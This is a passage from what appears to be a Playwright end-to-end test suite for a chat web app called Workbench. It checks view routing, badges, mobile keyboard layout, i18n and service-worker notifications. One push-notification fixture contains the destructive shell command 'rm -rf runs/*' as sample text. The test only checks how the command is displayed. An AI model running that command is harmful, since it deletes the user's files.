        await page.evaluate(() => WB.theme('opencode-dark'))  // the server's, as the checks after expect
        await page.evaluate(() => document.querySelectorAll('[data-e2e-probe]').forEach(e => e.remove()))
        await goTo('chat')
      }
    })
    if (desktop) await check('Stats and Settings are 1040 px of cards, two columns from 1100 px, Settings\' as CSS columns, short cards under short ones', async () => {
      await goTo('settings')
      // CSS columns, not a grid: a grid row as tall as its taller card left 1,000 px empty (the web app's review, 2026-11-26)
      const got = await page.evaluate(() => ({ w: document.querySelector('#view-settings .view-in')!.getBoundingClientRect().width,
        cols: Number(getComputedStyle(document.getElementById('settings')!).columnCount) || 1 }))
      if (got.w > 1041 || got.cols !== 2) throw new Error(JSON.stringify(got))
      await goTo('chat')
    })
    await check('the hash picks the view, Back walks back through them, anything else is the chat, and a notification\'s click opens it', async () => {
      const at = () => page.evaluate(() => ({ view: document.body.dataset.view, hash: location.hash,
        shown: ['chat', 'stats', 'studio', 'connect', 'settings'].filter(v => getComputedStyle(document.getElementById('view-' + v)!).display !== 'none'),
        current: [...document.querySelectorAll<HTMLElement>('#tabbar .tab[aria-current="page"]')].map(b => b.dataset.view),
        title: document.title, h1: [...document.querySelectorAll('h1')].filter(h => h.closest('.view')!.id === 'view-' + document.body.dataset.view).map(h => h.textContent) }))
      // #1339: the tab's title and the view's (hidden) heading name the view too
      const NAMES: Record<string, string> = { chat: 'Chat', stats: 'Stats', studio: 'Studio', connect: 'Connect', settings: 'Settings' }
      const is = async (v: string) => until(async () => { const a = await at(); return a.view === v && a.shown.join() === v && a.current.join() === v
        && a.title === `${NAMES[v]} · Workbench` && a.h1.join() === NAMES[v] })
        .catch(async () => { throw new Error(JSON.stringify(await at())) })
      await goTo('stats'); await is('stats')
      if ((await at()).hash !== '#stats') throw new Error(JSON.stringify(await at()))
      await goTo('settings'); await is('settings')
      await page.evaluate(() => history.back()); await is('stats')
      await page.evaluate(() => history.back()); await is('chat')
      await page.evaluate(() => { location.hash = 'settings' }); await is('settings')
      await page.evaluate(() => { location.hash = 'nowhere' }); await is('chat')
      await page.reload(); await is('chat')                // #nowhere is the chat still
      await page.evaluate(() => { location.hash = 'stats' }); await is('stats')
      await page.reload(); await is('stats')               // a reload stays on its view
      // the worker's message on a notification's click (sw.js: checked in node below)
      await page.evaluate(() => navigator.serviceWorker.dispatchEvent(new MessageEvent('message', { data: { kind: 'view', view: 'chat' } })))
      await is('chat')
      if ((await at()).hash !== '#chat') throw new Error(JSON.stringify(await at()))
    })
    await check('the Chat tab counts what Claude sends and the lines that it waits in the terminal while another view is shown, and clears on Chat', async () => {
      const badge = () => page.evaluate(() => {
        const b = document.querySelector<HTMLElement>('#tabbar .tab-badge')!, t = b.closest('.tab')!
        return { n: b.hidden ? '' : b.textContent, label: t.getAttribute('aria-label') }
      })
      await goTo('stats')
      wb('chat', 'reply', '--text', 'Badge one.')
      wb('chat', 'reply', '--text', 'Badge two.')
      const id = wb('chat', 'notice', '--tool', 'Bash', '--text', 'make badge').trim()
      await until(async () => (await badge()).n === '3').catch(async () => { throw new Error(JSON.stringify(await badge())) })
      if ((await badge()).label !== 'Chat, 3 new') throw new Error(JSON.stringify(await badge()))
      if (!(await page.locator('#tabbar .tab-badge').isVisible())) throw new Error('counted but not shown')
      await goTo('settings')                               // still away from the thread: still counted
      if ((await badge()).n !== '3') throw new Error(JSON.stringify(await badge()))
      await goTo('chat')
      await until(async () => (await badge()).n === '' && (await badge()).label === 'Chat')
      await until(async () => (await page.locator('.row.claude .bubble').last().textContent()).includes('Badge two.'))
      wb('chat', 'notice', '--done', id)                    // settled in the terminal: the line clears
      await until(async () => await page.locator('#driver-state').isHidden())
      wb('chat', 'reply', '--text', 'Seen on Chat.')       // shown: no count
      await until(async () => (await page.locator('.row.claude .bubble').last().textContent()).includes('Seen on Chat.'))
      if ((await badge()).n !== '') throw new Error('counted on Chat: ' + JSON.stringify(await badge()))
    })
    if (!desktop) await check('the bar steps aside while the keyboard is up, so the composer sits on the keyboard', async () => {
      // no browser here raises a keyboard: the visual viewport made short by hand, as one does
      const kb = (up: boolean) => page.evaluate((up: boolean) => {
        const vv = visualViewport
        if (up) { const h = innerHeight - 300; Object.defineProperty(vv!, 'height', { get: () => h, configurable: true }) }
        else delete (vv as any).height
        vv!.dispatchEvent(new Event('resize'))
      }, up)
      const at = () => page.evaluate(() => ({ kb: document.body.classList.contains('kb-open'), h: innerHeight - 300,
        nav: getComputedStyle(document.getElementById('tabbar')!).display, foot: document.getElementById('composer')!.getBoundingClientRect().bottom }))
      try {
        await kb(true)
        await until(async () => { const a = await at(); return a.kb && a.nav === 'none' && Math.abs(a.foot - a.h) <= 2 })
          .catch(async () => { throw new Error(JSON.stringify(await at())) })
        // and the hint with it (#1339)
        if (await page.evaluate(() => getComputedStyle(document.getElementById('hint')!).display) !== 'none') throw new Error('the hint stayed up')
      } finally { await kb(false) }
      await until(async () => { const a = await at(); return !a.kb && a.nav !== 'none' })
    })
    if (!desktop && engine === 'chromium') await check('on Android, where the whole page shrinks with the keyboard, the bar steps aside too (#1414)', async () => {
      // #1414 (2026-11-25): under interactive-widget=resizes-content Android's Chrome shrinks the
      // layout viewport with the visual one, so their difference never said a keyboard was up, and
      // the bar stayed between the composer and the keyboard. The page made short, as it does
      const vp = page.viewportSize()
      const at = () => page.evaluate(() => ({ kb: document.body.classList.contains('kb-open'), h: innerHeight,
        nav: getComputedStyle(document.getElementById('tabbar')!).display, foot: document.getElementById('composer')!.getBoundingClientRect().bottom }))
      await page.focus('#input')
      try {
        await page.setViewportSize({ width: vp.width, height: vp.height - 300 })
        await until(async () => { const a = await at(); return a.kb && a.nav === 'none' && Math.abs(a.foot - a.h) <= 2 })
          .catch(async () => { throw new Error(JSON.stringify(await at())) })
      } finally { await page.setViewportSize(vp) }
      await page.evaluate(() => document.getElementById('input')!.blur())
      await until(async () => { const a = await at(); return !a.kb && a.nav !== 'none' })
    })
    await check('window.WB gives the views the API, the view and its changes, the state, a toast and the chat\'s box', async () => {
      const got = await page.evaluate(async () => {
        const seen: string[] = []
        window._states = 0
        WB.on('view', (v: string) => seen.push(v))
        WB.on('state', (s: any) => { if (Array.isArray(s.messages)) window._states++ })
        const keys = Object.keys(WB).sort().join()
        const r = await WB.api('/api/state'), state = await r.json()
        const p = await WB.api('/api/seen', { method: 'POST', body: { ids: [] } })   // a JSON body, its type set
        const q = await WB.post('/api/seen', { ids: [] })                             // under POST_MS (#1391)
        location.hash = 'settings'
        for (let i = 0; i < 100 && WB.current() !== 'settings'; i++) await new Promise(r => setTimeout(r, 50))
        WB.toast('Saved.')
        const t = document.getElementById('toast')!
        return { keys, status: r.status, messages: Array.isArray(state.messages), posted: p.status, timed: [q.status, JSON.stringify(await q.json())], cur: WB.current(), seen,
          toast: t.classList.contains('on') && t.textContent }
      })
      if (JSON.stringify(got) !== JSON.stringify({ keys: 'api,ask,current,driver,holdTheme,on,post,roving,theme,toast,view', status: 200, messages: true, posted: 200, timed: [200, '{}'],
        cur: 'settings', seen: ['settings'], toast: 'Saved.' })) throw new Error(JSON.stringify(got))
      const was = await page.evaluate(() => window._states)
      wb('chat', 'reply', '--text', 'A state for the views.')
      await until(async () => await page.evaluate(() => window._states) > was)
      await goTo('chat')
    })
    const untoured = (opts: object = {}) => untouredContext({ ...ctxFor(device), serviceWorkers: 'block', ...opts })
    const sh = { engine, device, desktop, base, token, home, env, wb, until, check, sleep, goTo, context: ctx, browser, untoured }
    await statsView.check(page, sh)
    await settingsView.check(page, sh)
    await studioView.check(page, sh)
    await connectView.check(page, sh)
    await tourView.check(page, sh)
    await goTo('chat')
  }
}

// sw.js in node, in ``ctx``: its importScripts('/i18n.js') (its translations) run into the same context
function swLoad(ctx: any) {
  ctx.importScripts = (...paths: string[]) => paths.forEach(p => runInNewContext(readFileSync(join(ROOT, 'workbench/chat_static', p), 'utf8'), ctx))
  runInNewContext(readFileSync(join(ROOT, 'workbench/chat_static/sw.js'), 'utf8'), ctx)
}
// The worker's notification text, run in node against a given state (no browser shows a push);
// `left`, what the page left in the cache beside the key: its language and catalog (keepKey)
async function swSays(state: object, left: Record<string, unknown> = {}) {
  const ctx: any = { self: { addEventListener() {} },
    caches: { open: async () => ({ match: async (k: string) => k in left ? { text: async () => JSON.stringify(left[k]), json: async () => left[k] } : null }) },
    fetch: async (url: string) => { if (url !== '/api/latest') throw new Error('fetched ' + url); return { ok: true, json: async () => state } }, Date, Math, String }
  swLoad(ctx)
  return ctx.what()
}
await check('a push for a prompt waiting in the terminal says so, with the command as it is (#959)', async () => {
  const text = 'Claude is waiting for you in the terminal.'
  const note = { id: 'n1', ts: 250, from: 'notice', tool: 'Bash', what: 'rm -rf runs/*', text }
  const got = await swSays({ now: 300, push: {}, messages: [note] })
  if (got.title !== text || got.body !== 'rm -rf runs/*') throw new Error(JSON.stringify(got))
  const reply = await swSays({ now: 300, push: {}, messages: [note, { id: 'r1', ts: 260, from: 'claude', text: 'Tests pass' }] })
  if (reply.body !== 'Tests pass') throw new Error(JSON.stringify(reply))
})

await check("a push's title names the driver: a reply's own `driver`, else the listener's, else Workbench (#1319)", async () => {
  const oc = { id: 'r2', ts: 260, from: 'claude', text: 'Done', driver: { tool: 'opencode', model: 'p/m' } }
  const titles = [
    (await swSays({ now: 300, push: {}, messages: [oc] })).title,
    (await swSays({ now: 300, push: {}, messages: [{ id: 'r3', ts: 260, from: 'claude', text: 'Done' }], listener: { tool: 'opencode', driver: { tool: 'opencode' } } })).title,
    (await swSays({ now: 300, push: {}, messages: [{ id: 'r4', ts: 260, from: 'claude', text: 'Done', driver: { tool: 'claude' } }], listener: { driver: { tool: 'opencode' } } })).title,
    (await swSays({ now: 300, push: {}, messages: [{ id: 'r5', ts: 260, from: 'claude', text: 'Done' }], listener: null })).title,
    (await swSays({ now: 300, push: {}, messages: [], listener: { driver: { tool: 'opencode' } } })).title,
  ]
  if (JSON.stringify(titles) !== JSON.stringify(['OpenCode', 'OpenCode', 'Claude', 'Workbench', 'OpenCode'])) throw new Error(JSON.stringify(titles))
  const test = await swSays({ now: 300, push: { test: 299 }, messages: [], listener: { driver: { tool: 'opencode' } } })
  if (test.body !== "You'll hear from OpenCode here while you're away.") throw new Error(JSON.stringify(test))
})

await check('in English t() says every listed string exactly as written and tn() its English forms, as the page said them before i18n (the owner, 2026-12-04)', async () => {
  // no catalog ships: every string the page says (`web.py i18n strings`, the catalogs' keys) must come out of
  // t() byte for byte, its {name}s filled as the page's template literals were, and a plural's forms
  // chosen as the page's own `n === 1 ? … : …` were
  const ctx: any = { String, Object, RegExp, Map, Intl, JSON }
  runInNewContext(readFileSync(join(ROOT, 'workbench/chat_static/i18n.js'), 'utf8'), ctx)
  const listed = Object.keys(JSON.parse(execFileSync('python3', [join(ROOT, 'scripts/web.py'), 'i18n', 'strings'], { encoding: 'utf8' })).strings)
  const wrong = listed.filter(s => s.includes('|') ? false : ctx.t(s) !== s)
  if (ctx.lang() !== 'en' || ctx.dir() !== 'ltr' || wrong.length || listed.length < 300) throw new Error(JSON.stringify({ lang: ctx.lang(), wrong: wrong.slice(0, 5), n: listed.length }))
  const filled = [ctx.t('Not sent: {why}', { why: 'a {b} c' }), ctx.tn('{count} task|{count} tasks', 1), ctx.tn('{count} task|{count} tasks', 0),
    ctx.tn('{count} task|{count} tasks', 2), ctx.t('{a} and {b}', { a: 1 })]
  if (filled.join('\n') !== 'Not sent: a {b} c\n1 task\n0 tasks\n2 tasks\n1 and {b}') throw new Error(JSON.stringify(filled))
})

await check("a server string matches only the server's templates, and what it names is kept as sent (the 2026-12-04 review)", async () => {
  // the review: every catalog key with a {name} was a pattern, so wb's "<task>'s runner is still
  // running" took the page's '{n} running', and a task named "review" came back translated
  const ctx: any = { String, Object, RegExp, Map, Intl, JSON, Array }
  runInNewContext(readFileSync(join(ROOT, 'workbench/chat_static/i18n.js'), 'utf8'), ctx)
  ctx.i18nSet('de', { '{n} running': '{n} laufen', 'Changed by {who}': 'Geändert von {who}', 'review': 'Prüfung' }, ['Changed by {who}'])
  const got = [ctx.t("fix-login's runner is still running"), ctx.t('Changed by review'), ctx.t('{n} running', { n: 2 }), ctx.t('review')]
  if (JSON.stringify(got) !== JSON.stringify(["fix-login's runner is still running", 'Geändert von review', '2 laufen', 'Prüfung']))
    throw new Error(JSON.stringify(got))
  ctx.i18nSet('de', { 'Changed by {who}': 'Geändert von {who}' })  // no server list (an old worker's cache): no pattern
  if (ctx.t('Changed by you') !== 'Changed by you') throw new Error(ctx.t('Changed by you'))
})

await check("a notification is said in the page's language, the one the page left beside the key, and in English without one (i18n)", async () => {
  const state = { now: 300, push: {}, messages: [{ id: 'm1', ts: 260, from: 'user', text: 'hi' }] }
  const de = await swSays(state, { '/i18n': { lang: 'de', catalog: I18N_DE } })
  const en = await swSays(state)
  const broken = await swSays(state, { '/i18n': { lang: 'xx' } })  // no catalog: the English
  if (de.body !== 'Etwas Neues im Chat.' || en.body !== 'Something new in the chat.' || broken.body !== en.body)
    throw new Error(JSON.stringify({ de, en, broken }))
})

await check("a notification's click brings the thread: the open page told to show Chat, else a new one at #chat (#1284)", async () => {
  const on: Record<string, (e: any) => void> = {}, sent: unknown[] = [], opened: string[] = []
  let focused = 0
  const ctx = { self: { addEventListener: (ev: string, fn: (e: any) => void) => { on[ev] = fn }, location: { origin: 'http://x' },
    clients: { matchAll: async () => wins, openWindow: async (u: string) => { opened.push(u) } } }, caches: {}, URL, Date, Math, String }
  let wins = [{ url: 'http://x/#stats', postMessage: (m: unknown) => sent.push(m), focus: async () => { focused++ } }]
  swLoad(ctx)
  const click = async () => { let p; on.notificationclick({ notification: { close() {} }, waitUntil: (x: unknown) => { p = x } }); await p }
  await click()
  if (JSON.stringify(sent) !== '[{"kind":"view","view":"chat"}]' || focused !== 1 || opened.length) throw new Error(JSON.stringify({ sent, focused, opened }))
  wins = []
  await click()
  if (JSON.stringify(opened) !== '["/#chat"]') throw new Error(JSON.stringify(opened))
})

await check("a push from one of two conversations opens it (#t/<id>) under its own tag, and a url not the page's own opens the chat (#1703)", async () => {
  const got = await swSays({ now: 300, push: {}, messages: [{ id: 'r6', ts: 260, from: 'claude', text: 'Done', thread: 'claude:s2' }] })
  if (got.thread !== 'claude:s2') throw new Error(JSON.stringify(got))
  if ((await swSays({ now: 300, push: {}, messages: [{ id: 'r7', ts: 260, from: 'claude', text: 'Done' }] })).thread !== undefined)
    throw new Error('a thread with none')  // one conversation: as before
  const on: Record<string, (e: any) => void> = {}, sent: unknown[] = [], opened: string[] = [], shown: any[] = []
  let wins: unknown[] = [{ url: 'http://x/#chat', postMessage: (m: unknown) => sent.push(m), focus: async () => {} }]
  const ctx = { self: { addEventListener: (ev: string, fn: (e: any) => void) => { on[ev] = fn }, location: { origin: 'http://x' },
    registration: { showNotification: async (title: string, o: object) => { shown.push({ title, ...o }) } },
    clients: { matchAll: async () => wins, openWindow: async (u: string) => { opened.push(u) } } },
    caches: { open: async () => ({ match: async () => null }) },
    fetch: async () => ({ ok: true, json: async () => ({ now: 300, push: {}, messages: [{ id: 'r8', ts: 260, from: 'claude', text: 'Hi', thread: 'opencode:ses_b' }] }) }),
    URL, Date, Math, String }
  swLoad(ctx)
  let p: unknown
  on.push({ waitUntil: (x: unknown) => { p = x } }); await p
  if (shown[0].tag !== 'wb-chat-opencode:ses_b' || shown[0].data.url !== '/#t/opencode:ses_b') throw new Error(JSON.stringify(shown))
  sent.length = 0  // the push's own word to the open page ({kind: 'push'})
  const click = async (data: unknown) => { let q; on.notificationclick({ notification: { close() {}, data }, waitUntil: (x: unknown) => { q = x } }); await q }
  await click(shown[0].data)
  await click({ url: 'https://elsewhere/#t/x' })
  wins = []
  await click(shown[0].data)
  if (JSON.stringify(sent) !== '[{"kind":"view","view":"t/opencode:ses_b"},{"kind":"view","view":"chat"}]'
      || JSON.stringify(opened) !== '["/#t/opencode:ses_b"]') throw new Error(JSON.stringify({ sent, opened }))
})

await check("a push for a sandboxed conversation's reply says the fixed line /api/latest gives in its place, never the reply, and opens that conversation (sandbox phase 4, 2026-12-07)", async () => {
  // the line is the server's (chat.latest, lane A: the push carries no payload); the worker says it as given
  const got = await swSays({ now: 300, push: {}, messages: [{ id: 'r9', ts: 260, from: 'claude', text: 'a reply from sandbox: browse', thread: 'opencode:ses_sb' }] })
  if (got.body !== 'a reply from sandbox: browse' || got.thread !== 'opencode:ses_sb') throw new Error(JSON.stringify(got))
})

try {
  await run('webkit', 'iPhone 13')
  await run('chromium', 'Pixel 7')
  await run('chromium', DESKTOP)
} finally {
  if (server && server.exitCode === null) server.kill('SIGTERM')
  rmSync(home, { recursive: true, force: true })
}
console.log(failed ? `\n${failed} failed` : '\nall passed')
process.exit(failed ? 1 : 0)
